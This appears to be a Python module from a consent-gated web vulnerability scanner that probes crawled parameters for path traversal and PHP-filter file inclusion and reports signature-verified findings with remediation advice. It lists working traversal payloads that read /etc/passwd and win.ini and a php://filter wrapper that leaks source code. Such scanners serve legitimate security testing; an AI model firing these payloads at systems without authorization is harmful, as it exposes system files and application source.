"""Local file inclusion / path traversal with content-signature verification.

A traversal counts as verified only when the response body matches a precise
file signature (passwd entry, win.ini section, decoded PHP source). The old
'any page containing the word base64 = LFI' heuristic is gone.
"""

from __future__ import annotations

import base64
import binascii
from typing import AsyncIterator
from urllib.parse import quote

from apollo.core.consent import Capability
from apollo.core.models import Finding, Severity
from apollo.modules.base import BaseModule, ModuleContext, make_marker
from apollo.core.http import TimedResponse
from httpx import HTTPError
import asyncio

_UNIX_TARGETS = [
    ("../../../../../../etc/passwd", "root:x:0:0:"),
    ("../../../../../../etc/hosts", "127.0.0.1"),
]
_WIN_TARGETS = [
    ("..\\..\\..\\..\\..\\windows\\win.ini", "[extensions]"),
    ("....\\\\....\\\\....\\windows\\win.ini", "[fonts]"),
]
_PHP_FILTER = "php://filter/convert.base64-encode/resource="


class LFIModule(BaseModule):
    name = "lfi"
    description = "Path traversal / LFI with signature-verified content"
    tags = ("active",)
    requires = ("active_tests",)

    async def run(self, ctx: ModuleContext) -> AsyncIterator[Finding]:
        if not await ctx.consent.require(
            Capability.ACTIVE_TESTS, "path-traversal probes on discovered parameters"
        ):
            return
        params = ctx.crawl.params[:25]
        for inj in params:
            async for finding in self._test_param(ctx, inj):
                yield finding

    async def _test_param(self, ctx: ModuleContext, inj) -> AsyncIterator[Finding]:
        for payload, signature in [*_UNIX_TARGETS, *_WIN_TARGETS]:
            try:
                resp = await ctx.client.get(inj.url, params={inj.param: payload})
            except (HTTPError, asyncio.TimeoutError):
                return
            if resp.status_code == 200 and resp.text and signature.lower() in resp.text.lower():
                yield self._traversal_finding(inj, payload, signature, resp)
                return

        php_marker = make_marker("apl")
        probe_file = f"index{php_marker}.php"
        try:
            resp = await ctx.client.get(inj.url, params={inj.param: _PHP_FILTER + probe_file})
        except (HTTPError, asyncio.TimeoutError):
            return
        if resp.status_code == 200 and resp.text:
            try:
                decoded = base64.b64decode(resp.text.strip(), validate=True)
            except (binascii.Error, ValueError):
                decoded = b""
            if b"<?php" in decoded or b"<?= " in decoded:
                yield Finding(
                    module=self.name,
                    title=f"LFI with PHP filter wrapper in '{inj.param}'",
                    type="lfi_php_filter",
                    severity=Severity.CRITICAL,
                    url=inj.url,
                    param=inj.param,
                    method=inj.method.upper(),
                    payload=_PHP_FILTER + probe_file,
                    description="Base64 filter wrapper returned decodable PHP source.",
                    remediation="Normalize paths; allowlist includes; disable URL wrappers in PHP config.",
                    cwe="CWE-98",
                    confidence=0.95,
                    verified=True,
                    evidence=resp.to_evidence(),
                )

    @staticmethod
    def _traversal_finding(inj, payload: str, signature: str, resp: TimedResponse) -> Finding:
        os_hint = "Windows" if "win.ini" in payload else "Unix"
        return Finding(
            module="lfi",
            title=f"Path traversal reading {os_hint} system file via '{inj.param}'",
            type="path_traversal",
            severity=Severity.CRITICAL,
            url=inj.url,
            param=inj.param,
            method=inj.method.upper(),
            payload=payload,
            description=f"Response contained expected marker for the requested file ({signature!r}).",
            remediation="Canonicalize user paths against an allowlist before use; chroot/jail where possible.",
            cwe="CWE-22",
            confidence=0.95,
            verified=True,
            evidence=resp.to_evidence(),
        )
